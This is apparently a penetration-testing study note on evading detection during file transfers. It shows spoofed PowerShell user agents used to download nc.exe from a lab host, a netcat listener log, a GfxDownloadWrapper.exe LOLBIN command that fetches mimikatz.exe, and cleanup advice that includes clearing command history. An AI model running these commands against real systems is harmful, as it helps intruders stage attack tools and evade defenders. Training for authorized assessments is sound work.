---
module: File Transfers
category: methodology
os: [linux, windows]
tags:
  - cpts
  - file-transfer
  - evasion
  - lolbas
  - gtfobins
  - powershell
---

# Basic File Transfer Detection Evasion

Techniques for reducing obvious file-transfer indicators during authorized assessments, including changing PowerShell user agents and using trusted living-off-the-land binaries.

See also [[Miscellaneous File Transfers — Cheatsheet]] for Netcat/Ncat, Bash `/dev/tcp`, PowerShell Remoting, and RDP transfer methods.

## Changing User Agent

If diligent administrators or defenders have blacklisted any non browser User Agents, [Invoke-WebRequest](https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-webrequest?view=powershell-7.1) contains a UserAgent parameter, which allows for changing the default user agent to one emulating Internet Explorer, Firefox, Chrome, Opera, or Safari. For example, if Chrome is used internally, setting this User Agent may make the request seem legitimate.

### Listing Out User Agents

```powershell
PS C:\>[Microsoft.PowerShell.Commands.PSUserAgent].GetProperties() | Select-Object Name,@{label="User Agent";Expression={[Microsoft.PowerShell.Commands.PSUserAgent]::$($_.Name)}} | fl 

Name : InternetExplorer User Agent : Mozilla/5.0 (compatible; MSIE 9.0; Windows NT; Windows NT 10.0; en-US) 

Name : FireFox User Agent : Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) Gecko/20100401 Firefox/4.0 

Name : Chrome User Agent : Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) AppleWebKit/534.6 (KHTML, like Gecko) Chrome/7.0.500.0 Safari/534.6 

Name : Opera User Agent : Opera/9.70 (Windows NT; Windows NT 10.0; en-US) Presto/2.2.1 

Name : Safari User Agent : Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) AppleWebKit/533.16 (KHTML, like Gecko) Version/5.0 Safari/533.16
```

### Request with Chrome User Agent

Invoking Invoke-WebRequest to download nc.exe using a Chrome User Agent:

```powershell
PS C:\> $UserAgent = [Microsoft.PowerShell.Commands.PSUserAgent]::Chrome 
PS C:\> Invoke-WebRequest http://10.10.10.32/nc.exe -UserAgent $UserAgent -OutFile "C:\Users\Public\nc.exe"
```

```bash
nc -lvnp 80 

listening on [any] 80 ... 

connect to [10.10.10.32] from (UNKNOWN) [10.10.10.132] 51313 GET /nc.exe HTTP/1.1 User-Agent: Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) AppleWebKit/534.6 (KHTML, Like Gecko) Chrome/7.0.500.0 Safari/534.6 Host: 10.10.10.32 Connection: Keep-Alive
```

## LOLBAS / GTFOBins

Application whitelisting may prevent you from using PowerShell or Netcat, and command-line logging may alert defenders to your presence. In this case, an option may be to use a "LOLBIN" (living off the land binary), alternatively also known as "misplaced trust binaries". An example LOLBIN is the Intel Graphics Driver for Windows 10 (GfxDownloadWrapper.exe), installed on some systems and contains functionality to download configuration files periodically. This download functionality can be invoked as follows:

### Transferring File with GfxDownloadWrapper.exe

```powershell
PS C:\> GfxDownloadWrapper.exe "http://10.10.10.132/mimikatz.exe" "C:\Temp\nc.exe"
```

Such a binary might be permitted to run by application whitelisting and be excluded from alerting. Other, more commonly available binaries are also available, and it is worth checking the [LOLBAS](https://lolbas-project.github.io/) project to find a suitable "file download" binary that exists in your environment. Linux's equivalent is the [GTFOBins](https://gtfobins.github.io/) project and is definitely also worth checking out.

## Verification

- Confirm the downloaded file exists at the intended destination path.
- Compare file size and hash against the known-good source when possible.
- Confirm the listener/request log shows the expected User-Agent or transfer path.
- Validate the file type/signature before executing it in an authorized lab.

```powershell
Get-Item 'C:\Users\Public\nc.exe' | Select-Object Name,Length,LastWriteTime
Get-FileHash 'C:\Users\Public\nc.exe' -Algorithm SHA256
```

```bash
sha256sum source-file received-file
```

## Cleanup

- Remove temporary files copied to staging locations (for example `C:\Users\Public\` or `C:\Temp\`).
- Stop temporary listeners (for example the `nc -lvnp 80` listener) when the transfer is complete.
- Clear command history or transcripts only if this is part of authorized assessment scope and local rules.

```powershell
Remove-Item 'C:\Users\Public\nc.exe' -Force -ErrorAction SilentlyContinue
```

## References

- [Invoke-WebRequest (Microsoft Learn)](https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-webrequest?view=powershell-7.1)
- [LOLBAS Project](https://lolbas-project.github.io/)
- [GTFOBins](https://gtfobins.github.io/)
